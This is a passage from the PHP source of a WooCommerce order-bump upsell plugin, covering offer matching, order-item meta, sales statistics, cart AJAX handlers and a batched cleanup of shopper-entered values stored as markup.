								array_push( $encountered_bump_key_array, $encountered_bump_array );
								array_push( $encountered_target_key_array, $wps_upsell_bump_target_key );
							}
						}

					endif;

					// 2nd foreach end for product id.

					// If target key is still empty means no target category is found yet.
					if ( 'smart' !== $wps_ubo_targeting_mode && empty( $encountered_bump_array ) && ! empty( $single_bump_array['wps_upsell_bump_target_categories'] ) && is_array( $single_bump_array['wps_upsell_bump_target_categories'] ) ) {

						foreach ( $single_bump_array['wps_upsell_bump_target_categories'] as $key => $single_category_id ) {

							// No target Id is found go for category,
							// Check if the category is in cart.
							$wps_upsell_bump_target_key = wps_ubo_lite_check_category_in_cart( $single_category_id );

							// If we product is present we get the cart key.
							if ( ! empty( $wps_upsell_bump_target_key ) ) {

								// Check offer product must be in stock.
								$offer_product = wc_get_product( $single_bump_array['wps_upsell_bump_products_in_offer'] );

								if ( empty( $offer_product ) ) {

									continue;
								}

								if ( 'publish' !== $offer_product->get_status() ) {

									continue;
								}

								if ( ! $offer_product->is_in_stock() ) {

									continue;
								}

								// Check if offer product is already in cart.
								if ( wps_ubo_lite_already_in_cart( $single_bump_array['wps_upsell_bump_products_in_offer'] ) && 'yes' === $global_skip_settings ) {

									continue;
								}

								// If everything is good just break !!
								$encountered_bump_array = $single_bump_id;

								// Push the data on same index.
								array_push( $encountered_bump_key_array, $encountered_bump_array );
								array_push( $encountered_target_key_array, $wps_upsell_bump_target_key );
							}
						} // Second foreach for category search end.
					}

					// Smart Offer Recommendations: smart / hybrid match from purchase patterns.
					if ( empty( $encountered_bump_array ) && 'static' !== $wps_ubo_targeting_mode ) {

						$wps_upsell_bump_target_key = Upsell_Order_Bump_Reco_Public::bump_smart_match( $single_bump_id, $single_bump_array );

						if ( ! empty( $wps_upsell_bump_target_key ) && Upsell_Order_Bump_Reco_Public::offer_product_is_available( $single_bump_array['wps_upsell_bump_products_in_offer'], $global_skip_settings ) ) {

							$encountered_bump_array = $single_bump_id;

							array_push( $encountered_bump_key_array, $encountered_bump_array );
							array_push( $encountered_target_key_array, $wps_upsell_bump_target_key );
						}
					}

					$session = WC()->session;

					if ( $session ) {
						$wps_is_shortcode = WC()->session->get( 'wps_is_shortcode' );
					}
					// If no target product/category not matched/added in bump.
					if ( empty( $encountered_bump_array ) && ( 'yes' === $is_global_funnel || true == $wps_is_shortcode ) ) {

						// Check offer product must be in stock.
						$offer_product = wc_get_product( $single_bump_array['wps_upsell_bump_products_in_offer'] );

						if ( empty( $offer_product ) ) {
							continue;
						}

						if ( 'publish' !== $offer_product->get_status() ) {

							continue;
						}

						if ( ! $offer_product->is_in_stock() ) {

							continue;
						}

						// Check if offer product is already in cart.
						if ( wps_ubo_lite_already_in_cart( $single_bump_array['wps_upsell_bump_products_in_offer'] ) && 'yes' === $global_skip_settings ) {

							continue;
						}

						// If everything is good just break !!
						$encountered_bump_array     = $single_bump_id;
						$wps_upsell_bump_target_key = 'NoTarGetProDuctIsGlobalFunnel'; // Just because for global there is not target product.

						// Push the data on same index.
						if ( ! empty( $encountered_bump_array ) ) {
							array_push( $encountered_bump_key_array, $encountered_bump_array );
						}
						if ( ! empty( $wps_upsell_bump_target_key ) ) {
							array_push( $encountered_target_key_array, $wps_upsell_bump_target_key );
						}
					}
				} else {

					// If offer product is not saved, continue.
					continue;
				}
			} // $order_bump_collection foreach end.

		} // Empty and Array Condition check for $order_bump_collection.

		if ( ! empty( $encountered_bump_key_array ) && ! empty( $encountered_target_key_array ) ) {

			$result = array(
				'encountered_bump_array'     => $encountered_bump_key_array, // Order Bump IDs to be shown.
				'wps_upsell_bump_target_key' => $encountered_target_key_array,
			);

			return $result;
		}
	}

	/**
	 * Add functionality after WC exists/loaded.
	 *
	 * @since    1.2.0
	 */
	public function woocommerce_init_ubo_functions() {
		// Check woocommrece class exists.

		// Cost calculations only when the offer is added.
		// Run late so pricing plugins ( e.g. tiered / quantity-based pricing ) that also
		// set cart item prices on this hook don't overwrite the bump offer price.
		// Only cart items added by a bump ( wps_discounted_price ) are touched.
		add_action( 'woocommerce_before_calculate_totals', array( $this, 'woocommerce_custom_price_to_cart_item' ), 999999 );

		// Disable quantity field at cart page.
		add_filter( 'woocommerce_cart_item_quantity', array( $this, 'disable_quantity_bump_product_in_cart' ), 10, 2 );

		// For Aerocheckout pages.
		add_filter( 'wfacp_show_item_quantity', array( $this, 'disable_quantity_field_in_aerocheckout' ), 10, 2 );

		add_filter( 'wfacp_show_undo_message_for_item', array( $this, 'hide_undo_notice_in_aerocheckout' ), 10, 2 );

		// Removing offer or target product manually by cart.
		add_action( 'woocommerce_remove_cart_item', array( $this, 'after_remove_product' ), 10, 2 );

		// Classic checkout Add Order Bump - Order Post meta.
		add_action( 'woocommerce_checkout_order_processed', array( $this, 'wps_mark_bump_order_if_needed' ), 10, 1 );
		// Store API / Checkout Block Add Order Bump - Order Post meta.
		add_action( 'woocommerce_store_api_checkout_order_processed', array( $this, 'wps_mark_bump_order_if_needed' ), 10, 1 );

				// Add Order Bump - Order Post meta.
		add_action( 'woocommerce_store_api_checkout_order_processed', array( $this, 'add_bump_order_post_meta' ), 10 );

		// Handle Order Bump Orders on Thankyou for Success Rate and Stats.
		add_action( 'woocommerce_thankyou', array( $this, 'report_sales_by_bump_handling' ), 15 );

		// Reset Order Bump session data.
		add_action( 'woocommerce_cart_emptied', array( $this, 'reset_order_bump' ), 11 );
		add_action( 'woocommerce_thankyou', array( $this, 'reset_session_variable' ), 55 );
		add_action( 'woocommerce_order_status_changed', array( $this, 'wps_send_custom_email_on_order_status_change' ), 10, 3 );

		// Add the custom price for the recommendation product on product page.
		add_action( 'woocommerce_before_calculate_totals', array( $this, 'wps_add_custom_price_to_cart_item' ) );

		add_action( 'woocommerce_checkout_create_order_line_item', array( $this, 'add_order_item_meta_new' ), 10, 4 );
				// Add meta data to order item for order review.
		add_action( 'woocommerce_checkout_create_order', array( $this, 'add_order_item_meta' ), 10 );

	}

	/**
	 * Mark order as bump order if needed.
	 *
	 * @param int $order_id The order ID.
	 */
	public function wps_mark_bump_order_if_needed( $order_id ) {
		$order = wc_get_order( $order_id );
		if ( ! $order ) {
			return;
		}

		$is_bump_order = false;

		foreach ( $order->get_items( 'line_item' ) as $item ) {
			$flag = $item->get_meta( 'is_order_bump_purchase', true );

			if ( 'true' === $flag || '1' === $flag || 1 === $flag || true === $flag ) {
				$is_bump_order = true;
				break;
			}
		}

		if ( $is_bump_order ) {
			$order->update_meta_data( 'wps_bump_order', 'true' );
			$order->update_meta_data( 'wps_bump_order_process_sales_stats', 'true' );
			$order->save();
		}
	}



	/**
	 * Add order item meta for new items.
	 *
	 * @param object $item         The order item.
	 * @param string $cart_item_key The cart item key.
	 * @param array  $values      The cart item values.
	 * @param object $order       The order object.
	 */
	public function add_order_item_meta_new( $item, $cart_item_key, $values, $order ) {

		// Mark if this item came from an Order Bump.
		if ( ! empty( $values['wps_ubo_offer_product'] ) ) {
			$item->update_meta_data( 'is_order_bump_purchase', 'true' );
		}

		// Save bump offer ID if available.
		if ( isset( $values['wps_ubo_bump_id'] ) ) {
			$item->update_meta_data( 'wps_order_bump_id', $values['wps_ubo_bump_id'] );
		}

		// Save custom form fields attached to the item.
		if ( ! empty( $values['wps_ubo_meta_form'] ) && is_array( $values['wps_ubo_meta_form'] ) ) {
			// Re-check against the bump, so carts saved before this check can't carry markup into the order.
			$meta_form = wps_ubo_lite_sanitize_bump_meta_form( $values['wps_ubo_meta_form'], $this->get_bump_for_meta_form( $values ) );
			foreach ( $meta_form as $field ) {
				$item->update_meta_data( sanitize_key( $field['name'] ), $field['value'] );
			}
		}

	}

	/**
	 * Add order item meta to bump product.
	 *
	 * @param    object $order      The order in which bump offer is added.
	 * @since    1.0.0
	 */
	public function add_order_item_meta( $order ) {

		$order_items = $order->get_items();

		if ( ! empty( $order_items ) && is_array( $order_items ) ) {

			foreach ( $order_items as $item_key => $single_order_item ) {

				if ( ! empty( $single_order_item->legacy_values['wps_ubo_offer_product'] ) ) {

					$single_order_item->update_meta_data( 'is_order_bump_purchase', 'true' );
				}

				if ( ! empty( $single_order_item->legacy_values['wps_ubo_bump_id'] ) ) {

					$single_order_item->update_meta_data( 'wps_order_bump_id', $single_order_item->legacy_values['wps_ubo_bump_id'] );
				}

				if ( ! empty( $single_order_item->legacy_values['wps_ubo_meta_form'] ) && is_array( $single_order_item->legacy_values['wps_ubo_meta_form'] ) ) {

					$meta_form = wps_ubo_lite_sanitize_bump_meta_form( $single_order_item->legacy_values['wps_ubo_meta_form'], $this->get_bump_for_meta_form( $single_order_item->legacy_values ) );
					foreach ( $meta_form as $field ) {
						$single_order_item->update_meta_data( $field['name'], $field['value'] );
					}
				}
			}
		}
	}

	/**
	 * The bump settings a cart item's meta form belongs to.
	 *
	 * @param  array $values Cart item values.
	 * @return array
	 */
	private function get_bump_for_meta_form( $values ) {

		if ( ! is_array( $values ) || ! isset( $values['wps_ubo_bump_id'] ) || '' === (string) $values['wps_ubo_bump_id'] ) {
			return array();
		}

		$bump_list = get_option( 'wps_ubo_bump_list', array() );
		$bump_id   = absint( $values['wps_ubo_bump_id'] );

		return ( is_array( $bump_list ) && ! empty( $bump_list[ $bump_id ] ) && is_array( $bump_list[ $bump_id ] ) ) ? $bump_list[ $bump_id ] : array();
	}

	/**
	 * Show order bump meta form values as plain text.
	 *
	 * The values were typed by the shopper, so they are escaped instead of going through
	 * wp_kses_post(). This also covers orders saved before the values were sanitized.
	 *
	 * @param  string        $display_value Display value.
	 * @param  object        $meta          Meta ( key, value ).
	 * @param  WC_Order_Item $item          Order item.
	 * @return string
	 */
	public static function escape_order_bump_meta_value( $display_value, $meta, $item = null ) {

		if ( ! is_object( $item ) || ! is_callable( array( $item, 'get_meta' ) ) || 'true' !== (string) $item->get_meta( 'is_order_bump_purchase', true ) ) {
			return $display_value;
		}

		if ( ! is_object( $meta ) || ! isset( $meta->value ) || ! is_scalar( $meta->value ) ) {
			return $display_value;
		}

		return esc_html( wps_ubo_lite_clean_meta_form_text( $meta->value ) );
	}

	/**
	 * Option set once the pre-WPS-8604 meta form values have been cleaned.
	 */
	const META_FORM_CLEANUP_OPTION = 'wps_ubo_meta_form_xss_cleanup_done';

	/**
	 * Clean order bump meta form values stored before WPS-8604, once.
	 *
	 * Runs on admin_init in batches; the flag is set only when nothing is left,
	 * so a large store finishes over a few admin page loads.
	 *
	 * @param int $batch       Rows per query.
	 * @param int $max_batches Queries per request.
	 * @return int Rows cleaned in this run.
	 */
	public static function maybe_clean_stored_bump_meta_form_values( $batch = 200, $max_batches = 10 ) {
		global $wpdb;

		if ( 'yes' === get_option( self::META_FORM_CLEANUP_OPTION ) ) {
			return 0;
		}

		$table = $wpdb->prefix . 'woocommerce_order_itemmeta';
		if ( $table !== $wpdb->get_var( $wpdb->prepare( 'SHOW TABLES LIKE %s', $table ) ) ) { // phpcs:ignore WordPress.DB.DirectDatabaseQuery
			return 0;
		}

		$batch       = max( 1, absint( $batch ) );
		$max_batches = max( 1, absint( $max_batches ) );
		$cleaned     = 0;
		$skip        = array( 0 );

		for ( $i = 0; $i < $max_batches; $i++ ) {

			// Shopper-facing ( non "_" ) meta of order bump items that still looks like markup.
			$rows = $wpdb->get_results( // phpcs:ignore WordPress.DB.DirectDatabaseQuery
				$wpdb->prepare(
					"SELECT m.meta_id, m.order_item_id, m.meta_value FROM {$table} m
					INNER JOIN {$table} f ON f.order_item_id = m.order_item_id AND f.meta_key = 'is_order_bump_purchase'
					WHERE m.meta_key NOT LIKE %s
					AND m.meta_key NOT IN ( 'is_order_bump_purchase', 'wps_order_bump_id' )
					AND ( m.meta_value LIKE %s OR m.meta_value LIKE %s OR m.meta_value LIKE %s OR m.meta_value LIKE %s OR m.meta_value LIKE %s )
					AND m.meta_id NOT IN ( " . implode( ',', array_map( 'absint', $skip ) ) . ' )
					ORDER BY m.meta_id ASC LIMIT %d', // phpcs:ignore WordPress.DB.PreparedSQL.InterpolatedNotPrepared
					$wpdb->esc_like( '_' ) . '%',
					'%<%',
					'%>%',
					'%&lt;%',
					'%&gt;%',
					'%&quot;%',
					$batch
				)
			);

			if ( empty( $rows ) ) {
				update_option( self::META_FORM_CLEANUP_OPTION, 'yes', false );
				return $cleaned;
			}

			foreach ( $rows as $row ) {
				// Serialized ( array / object ) meta is not shopper text: leave it.
				if ( is_serialized( $row->meta_value ) ) {
					$skip[] = (int) $row->meta_id;
					continue;
				}

				$clean = wps_ubo_lite_clean_meta_form_text( $row->meta_value );
				$wpdb->update( $table, array( 'meta_value' => $clean ), array( 'meta_id' => (int) $row->meta_id ) ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery, WordPress.DB.SlowDBQuery.slow_db_query_meta_value
				wp_cache_delete( (int) $row->order_item_id, 'order_item_meta' );

				// A value the cleaner can't change ( e.g. a lone "&" + "quot;" pair ) must not loop.
				if ( $clean === $row->meta_value ) {
					$skip[] = (int) $row->meta_id;
				}
				++$cleaned;
			}
		}

		return $cleaned;
	}

	/**
	 * Hide Order Bump meta from order items.
	 *
	 * @param array $formatted_meta formatted meta.
	 *
	 * @since       1.4.0
	 */
	public function hide_order_bump_meta( $formatted_meta ) {

		if ( ! empty( $formatted_meta ) && is_array( $formatted_meta ) ) {

			// Hide bump id meta for both Customers and Admin.
			foreach ( $formatted_meta as $key => $meta ) {

				if ( ! empty( $meta->key ) && 'wps_order_bump_id' === $meta->key ) {

					unset( $formatted_meta[ $key ] );
				}
			}

			// To hide bump purchase meta only for Customers place the below foreach loop in a condition( ! is_admin() ).

			foreach ( $formatted_meta as $key => $meta ) {

				if ( ! empty( $meta->key ) && 'is_order_bump_purchase' === $meta->key ) {

					unset( $formatted_meta[ $key ] );
				}
			}
		}

		return $formatted_meta;
	}

	/**
	 * Add Order Bump - Order Post meta.
	 *
	 * @param string $order_id order id.
	 *
	 * @since    1.0.0
	 */
	public function add_bump_order_post_meta( $order_id ) {

		$order = new WC_Order( $order_id );

		$order_items = $order->get_items();

		if ( ! empty( $order_items ) && is_array( $order_items ) ) {

			foreach ( $order_items as $item_id => $single_item ) {

				if ( ! empty( wc_get_order_item_meta( $item_id, 'is_order_bump_purchase', true ) ) ) {

					if ( OrderUtil::custom_orders_table_usage_is_enabled() ) {
						// HPOS usage is enabled.
						$order->update_meta_data( 'wps_bump_order', 'true' );
						$order->update_meta_data( 'wps_bump_order_process_sales_stats', 'true' );
						$order->save();
					} else {
						// Add post meta as this is a Order Bump order.
						update_post_meta( $order_id, 'wps_bump_order', 'true' );

						// Add post meta for processing Success Rate and Stats on Thankyou page.
						update_post_meta( $order_id, 'wps_bump_order_process_sales_stats', 'true' );
					}
					break;
				}
			}
		}
	}

	/**
	 * Handle Order Bump Orders on Thankyou for Success Rate and Stats.
	 *
	 * @param string $order_id order id.
	 *
	 * @since    1.4.0
	 */
	public function report_sales_by_bump_handling( $order_id ) {

		if ( ! $order_id ) {

			return;
		}
		// Get Order Object.
		$order = new WC_Order( $order_id );

		// Process once and only for Order Bump orders.
		if ( OrderUtil::custom_orders_table_usage_is_enabled() ) {
			// HPOS usage is enabled.
			$bump_order = $order->get_meta( 'wps_bump_order_process_sales_stats', true );
		} else {
			$bump_order = get_post_meta( $order_id, 'wps_bump_order_process_sales_stats', true );
		}

		if ( empty( $bump_order ) ) {

			return;
		}

		$order = new WC_Order( $order_id );

		if ( empty( $order ) ) {

			return;
		}

		$processed_order_statuses = array(
			'processing',
			'completed',
			'on-hold',
		);

		if ( ! in_array( $order->get_status(), $processed_order_statuses, true ) ) {

			return;
		}

		$order_items = $order->get_items();

		if ( ! empty( $order_items ) && is_array( $order_items ) ) {

			foreach ( $order_items as $item_id => $single_item ) {

				if ( ! empty( wc_get_order_item_meta( $item_id, 'is_order_bump_purchase', true ) ) && ! empty( wc_get_order_item_meta( $item_id, 'wps_order_bump_id', true ) ) ) {

					$order_bump_item_total = wc_get_order_item_meta( $item_id, '_line_total', true );

					// Add Order Bump Success count and Total Sales for the respective Order Bump.
					$sales_by_bump = new Wps_Upsell_Order_Bump_Report_Sales_By_Bump( wc_get_order_item_meta( $item_id, 'wps_order_bump_id', true ) );

					$sales_by_bump->add_bump_success_count();
					$sales_by_bump->add_bump_total_sales( $order_bump_item_total );

					// Delete bump id as it might change so no need to associate the order item with it.
					wc_delete_order_item_meta( $item_id, 'wps_order_bump_id' );
				}
			}
		}

		/**
		 * Delete Order Bump sales stats meta so that this is processed only once.
		 */
		if ( OrderUtil::custom_orders_table_usage_is_enabled() ) {
			// HPOS usage is enabled.
			$order->delete_meta_data( 'wps_bump_order_process_sales_stats' );
			$order->save();
		} else {
			delete_post_meta( $order_id, 'wps_bump_order_process_sales_stats' );
		}
	}

	/**
	 * On successful order reset data.
	 *
	 * @param string $order_id The order id.
	 *
	 * @since    1.0.0
	 */
	public function reset_session_variable( $order_id = '' ) {

		if ( class_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro' ) ) {
			$pro_class = new Upsell_Order_Bump_Offer_For_Woocommerce_Pro( 'Order Bump', '2.3.1' );
			$pro_class->exclusive_limit_callback( $order_id );
		}

		// Destroy session on order completed.
		wps_ubo_session_destroy();
	}


	/**
	 * Send a custom email notification when the WooCommerce order status changes.
	 *
	 * @param int    $order_id   The ID of the order whose status has changed.
	 * @param string $old_status The previous status of the order.
	 * @param string $new_status The new status of the order.
	 */
	public function wps_send_custom_email_on_order_status_change( $order_id, $old_status, $new_status ) {
		// Make sure the order ID is valid.
		if ( ! $order_id ) {
			return;
		}
		// Check if the new status is 'completed'.
		if ( 'completed' !== $new_status ) {
			return;
		}

		if ( class_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro' ) ) {
			$pro_class = new Upsell_Order_Bump_Offer_For_Woocommerce_Pro( 'Order Bump', '2.4.0' );
			$pro_class->wps_coupon_mail_send_callback( $order_id );
		}
	}

	/**
	 * On successful order reset data.
	 *
	 * @param string $order_id The order id.
	 *
	 * @since    1.0.0
	 */
	public function reset_order_bump( $order_id = '' ) {

		// Destroy session on order completed.
		wps_ubo_session_destroy();
	}

	/**
	 * Add selected product product to cart ( by button )
	 *
	 * @since    1.0.0
	 */
	public function wps_add_the_product() {
		 // The id of the offer to be added.
		check_ajax_referer( 'wps_ubo_lite_nonce', 'nonce' );
		$bump_product_id = ! empty( $_POST['id'] ) ? sanitize_text_field( wp_unslash( $_POST['id'] ) ) : '';

		$bump_discounted_price = ! empty( $_POST['discount'] ) ? sanitize_text_field( wp_unslash( $_POST['discount'] ) ) : '';
		$bump_index            = ! empty( $_POST['bump_index'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_index'] ) ) : '';
		$bump_target_cart_key  = ! empty( $_POST['bump_target_cart_key'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_target_cart_key'] ) ) : '';
		$order_bump_id         = ! empty( $_POST['order_bump_id'] ) ? sanitize_text_field( wp_unslash( $_POST['order_bump_id'] ) ) : '';
		$smart_offer_upgrade   = ! empty( $_POST['smart_offer_upgrade'] ) ? sanitize_text_field( wp_unslash( $_POST['smart_offer_upgrade'] ) ) : '';
		$form_data             = ! empty( $_POST['form_data'] ) ? map_deep( wp_unslash( $_POST['form_data'] ), 'sanitize_text_field' ) : array();

		$wps_upsell_bumps_list = get_option( 'wps_ubo_bump_list', array() );
		$wps_single_bump_offer = $wps_upsell_bumps_list[ absint( $order_bump_id ) ];

		// Guest-submitted: keep only the fields this bump defines, as plain text.
		$form_data = wps_ubo_lite_sanitize_bump_meta_form( $form_data, $wps_single_bump_offer );

		// Now Fetch data via bump id.
		$wps_bump_discounted_price = $wps_single_bump_offer['wps_upsell_bump_offer_discount_price'] . '+' . $wps_single_bump_offer['wps_upsell_offer_price_type'];
		$wps_bump_product_id = $wps_single_bump_offer['wps_upsell_bump_products_in_offer'];
		$wps_smart_offer_upgrade = $wps_single_bump_offer['wps_ubo_offer_replace_target'];

		// Quantity of product.
		$wps_qty_variable = ! empty( $_POST['wps_qty_variable'] ) ? sanitize_text_field( wp_unslash( $_POST['wps_qty_variable'] ) ) : '1';

		$active_plugin = get_option( 'active_plugins', false );
		if ( in_array( 'woo-gift-cards-lite/woocommerce_gift_cards_lite.php', $active_plugin, true ) && wps_ubo_lite_if_pro_exists() && ! empty( $form_data ) ) {
			$gift_card_form = array(
				'wps_wgm_to_email'      => '',
				'wps_wgm_from_name'     => '',
				'wps_wgm_message'       => '',
				'delivery_method'       => '',
				'wps_wgm_price'         => '',
				'wps_wgm_selected_temp' => '',
			);
			$gift_card_data = get_post_meta( $wps_bump_product_id, 'wps_wgm_pricing' );
			foreach ( $gift_card_data as $key => $value ) {
				$gift_card_form = array_merge(
					$gift_card_form,
					array(
						'wps_wgm_price'         => $value['default_price'],
						'wps_wgm_selected_temp' => $value['template'][0],
					)
				);
			}

			foreach ( $form_data as $key => $value ) {
				if ( 'from' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_from_name' => $value['value'] ) );
				} elseif ( 'gift message' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_message' => $value['value'] ) );
				} elseif ( 'mail to recepient' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_to_email' => $value['value'] ) );
				}
			}

			$cart_item_data = array(
				'wps_ubo_offer_product' => true,
				'wps_ubo_offer_index'   => $bump_index,
				'wps_ubo_bump_id'       => $order_bump_id,
				'wps_discounted_price'  => $wps_bump_discounted_price,
				'wps_ubo_target_key'    => $bump_target_cart_key,
				'flag_' . uniqid()      => true,
				'wps_ubo_meta_form'     => $form_data,
				'product_meta'          => array( 'meta_data' => $gift_card_form ),
			);
		} else {
			$cart_item_data = array(
				'wps_ubo_offer_product' => true,
				'wps_ubo_offer_index'   => $bump_index,
				'wps_ubo_bump_id'       => $order_bump_id,
				'wps_discounted_price'  => $wps_bump_discounted_price,
				'wps_ubo_target_key'    => $bump_target_cart_key,
				'flag_' . uniqid()      => true,
				'wps_ubo_meta_form'     => $form_data,
			);
		}

		$_product = wc_get_product( $wps_bump_product_id );

		$added = 'added';

		if ( wps_ubo_lite_reload_required_after_adding_offer( $_product ) ) {

			$added = 'subs_reload';
		}

		if ( ! empty( $_product ) && $_product->has_child() ) {

			// Generate default price html.
			$bump_price_html = wps_ubo_lite_custom_price_html( $wps_bump_product_id, $wps_bump_discounted_price );

			$response = array(
				'key'     => 'true',
				'message' => $bump_price_html,
			);

			// Now we have to add a pop up.
			echo wp_json_encode( $response );
		} elseif ( ! empty( $_product ) ) {

			// If simple product or any single variations.
			// Add to cart the same.

			// WPS-8423: use the bump's quantity setting ( fixed / variable within min-max ),
			// and update the existing offer line instead of adding a duplicate one.
			$wps_qty_variable = wps_ubo_lite_get_allowed_offer_qty( $wps_single_bump_offer, $wps_qty_variable );
			$wps_existing_key = wps_ubo_lite_get_offer_cart_item_key( str_replace( 'index_', '', $bump_index ), $order_bump_id );
			if ( ! empty( $wps_existing_key ) ) {
				WC()->cart->set_quantity( $wps_existing_key, $wps_qty_variable, true );
				WC()->session->set( 'bump_offer_status', 'added' );
				WC()->session->set( "bump_offer_status_$bump_index", $wps_existing_key );
				echo wp_json_encode( $added );
				wp_die();
			}

			$bump_offer_cart_item_key = WC()->cart->add_to_cart( $wps_bump_product_id, $quantity = $wps_qty_variable, $variation_id = 0, $variation = array(), $cart_item_data );

			// Add Order Bump Offer Accept Count for the respective Order Bump.
			$sales_by_bump = new Wps_Upsell_Order_Bump_Report_Sales_By_Bump( $order_bump_id );
			$sales_by_bump->add_offer_accept_count();

			if ( is_plugin_active( 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php' ) ) {

				$sales_by_bump->add_offer_accept_count_pro();
			}

			WC()->session->set( 'bump_offer_status', 'added' );
			WC()->session->set( "bump_offer_status_$bump_index", $bump_offer_cart_item_key );

			// Smart offer Upgrade.
			if ( wps_ubo_lite_if_pro_exists() && 'yes' === $wps_smart_offer_upgrade ) {

				// Get all saved bumps.
				$wps_ubo_bump_callback          = Upsell_Order_Bump_Offer_For_Woocommerce::$wps_upsell_bump_list_callback_function;
				$wps_ubo_offer_array_collection = Upsell_Order_Bump_Offer_For_Woocommerce::$wps_ubo_bump_callback();

				$encountered_bump_array = ! empty( $wps_ubo_offer_array_collection[ $order_bump_id ] ) ? $wps_ubo_offer_array_collection[ $order_bump_id ] : array();

				$wps_upsell_bump_replace_target = ! empty( $encountered_bump_array['wps_ubo_offer_replace_target'] ) ? $encountered_bump_array['wps_ubo_offer_replace_target'] : '';

				if ( 'yes' === $wps_upsell_bump_replace_target && class_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro' ) && method_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro', 'wps_ubo_upgrade_offer' ) ) {

					Upsell_Order_Bump_Offer_For_Woocommerce_Pro::wps_ubo_upgrade_offer( $bump_offer_cart_item_key, $bump_target_cart_key );
				}
			}

			/**
			 * After v1.3.0 (pro)
			 * Apply Exclusive Limits in case of pro is active.
			 */
			if ( wps_ubo_lite_if_pro_exists() ) {
				if ( class_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro' ) ) {
					if ( method_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro', 'wps_ubo_manage_exclusive_limit' ) ) {
						$single_bump_id = str_replace( 'index_', '', $bump_index );
						if ( true === Upsell_Order_Bump_Offer_For_Woocommerce_Pro::wps_ubo_manage_exclusive_limit( $single_bump_id ) ) {
							$associations = WC()->session->get( 'bump_offer_associations' );

							if ( null !== $associations ) {
								$associations .= '___';
							} else {
								$associations = '';
							}

							$associations .= $bump_index;

							WC()->session->set( 'bump_offer_associations', $associations );
						}
					}
				}
			}

			echo wp_json_encode( $added );
		}

		wp_die();
	}

	/**
	 * Remove the selected variation as bump offer product to cart ( by button )
	 *
	 * @since    1.0.0
	 */
	public function wps_remove_offer_product() {
		check_ajax_referer( 'wps_ubo_lite_nonce', 'nonce' );
		$bump_index = ! empty( $_POST['bump_index'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_index'] ) ) : '';

		// WPS-8423: find the offer line by bump id too ( session index can differ ).
		$order_bump_id = ! empty( $_POST['order_bump_id'] ) ? absint( $_POST['order_bump_id'] ) : '';
		$wps_offer_key = wps_ubo_lite_get_offer_cart_item_key( str_replace( 'index_', '', $bump_index ), $order_bump_id );
		if ( ! empty( $wps_offer_key ) ) {

			WC()->cart->remove_cart_item( $wps_offer_key );
		}

		WC()->session->__unset( "bump_offer_status_$bump_index" );

		/**
		 * After v1.3.0 (pro)
		 * Apply Exclusive Limits in case of pro is active.
		 */
		if ( wps_ubo_lite_if_pro_exists() ) {

			if ( class_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro' ) ) {
				if ( method_exists( 'Upsell_Order_Bump_Offer_For_Woocommerce_Pro', 'wps_ubo_manage_exclusive_limit' ) ) {
					$single_bump_id = str_replace( 'index_', '', $bump_index );
					if ( true === Upsell_Order_Bump_Offer_For_Woocommerce_Pro::wps_ubo_manage_exclusive_limit( $single_bump_id ) ) {
						$associations = WC()->session->get( 'bump_offer_associations' );
						$associations = array_unique( explode( '___', $associations ) );
						$key          = array_search( $bump_index, $associations, true );
						unset( $associations[ $key ] );
						WC()->session->set( 'bump_offer_associations', implode( '___', $associations ) );
					}
				}
			}
		}

		echo wp_json_encode( 'removed' );

		wp_die();
	}

	/**
	 * Add selected variation as bump offer product to cart ( by button )
	 *
	 * @since    1.0.0
	 */
	public function wps_variation_select_added() {
		check_ajax_referer( 'wps_ubo_lite_nonce', 'nonce' );
		$wps_order_bump_id = ! empty( $_POST['wps_order_bump_id'] ) ? sanitize_text_field( wp_unslash( $_POST['wps_order_bump_id'] ) ) : '';

		// Get all the data via bump id.
		$wps_upsell_bumps_list = get_option( 'wps_ubo_bump_list', array() );
		$wps_single_bump_offer = $wps_upsell_bumps_list[ absint( $wps_order_bump_id ) ];

		// Now Fetch data via bump id.
		$bump_offer_discount = $wps_single_bump_offer['wps_upsell_bump_offer_discount_price'] . '+' . $wps_single_bump_offer['wps_upsell_offer_price_type'];
		$bump_offer_id = $wps_single_bump_offer['wps_upsell_bump_products_in_offer'];

		$attributes_selected_options = ! empty( $_POST['attributes_selected_options'] ) ? array_map( 'sanitize_text_field', wp_unslash( $_POST['attributes_selected_options'] ) ) : array();

		// Got all values to search for variation id from selected attributes.
		$product = wc_get_product( $bump_offer_id );

		if ( empty( $product ) ) {

			echo wp_json_encode( esc_html__( 'Product Not Found.', 'upsell-order-bump-offer-for-woocommerce' ) );
			return;
		}

		$product_data_store         = new WC_Product_Data_Store_CPT();
		$variation_id               = $product_data_store->find_matching_product_variation( $product, $attributes_selected_options );
		$selected_variation_product = wc_get_product( $variation_id );

		// Image to reflect on select change.
		$image_id = get_post_thumbnail_id( $variation_id );

		if ( ! empty( $image_id ) ) {

			$html           = wc_get_gallery_image_html( $image_id, true );
			$bump_var_image = apply_filters( 'woocommerce_single_product_image_thumbnail_html', $html, $image_id );
		} else {

			// If no variation image is present show default one.
			$bump_var_image = wps_ubo_lite_get_bump_image( $bump_offer_id );
		}

		// Variation id will be empty if selected variation is not available.
		if ( empty( $variation_id ) || empty( $selected_variation_product ) ) {

			$response = array(
				'key'     => 'not_available',
				'message' => '<p class="stock out-of-stock">' . esc_html__( 'Sorry, this variation is not available.', 'upsell-order-bump-offer-for-woocommerce' ) . '</p>',
				'image'   => $bump_var_image,
			);
			echo wp_json_encode( $response );
		} else if ( ! empty( $variation_id ) || ! empty( $selected_variation_product ) ) {

			// Check if in stock?
			if ( ! $selected_variation_product->is_in_stock() ) {

				// Out of stock.
				$response = array(

					'key'     => 'stock',
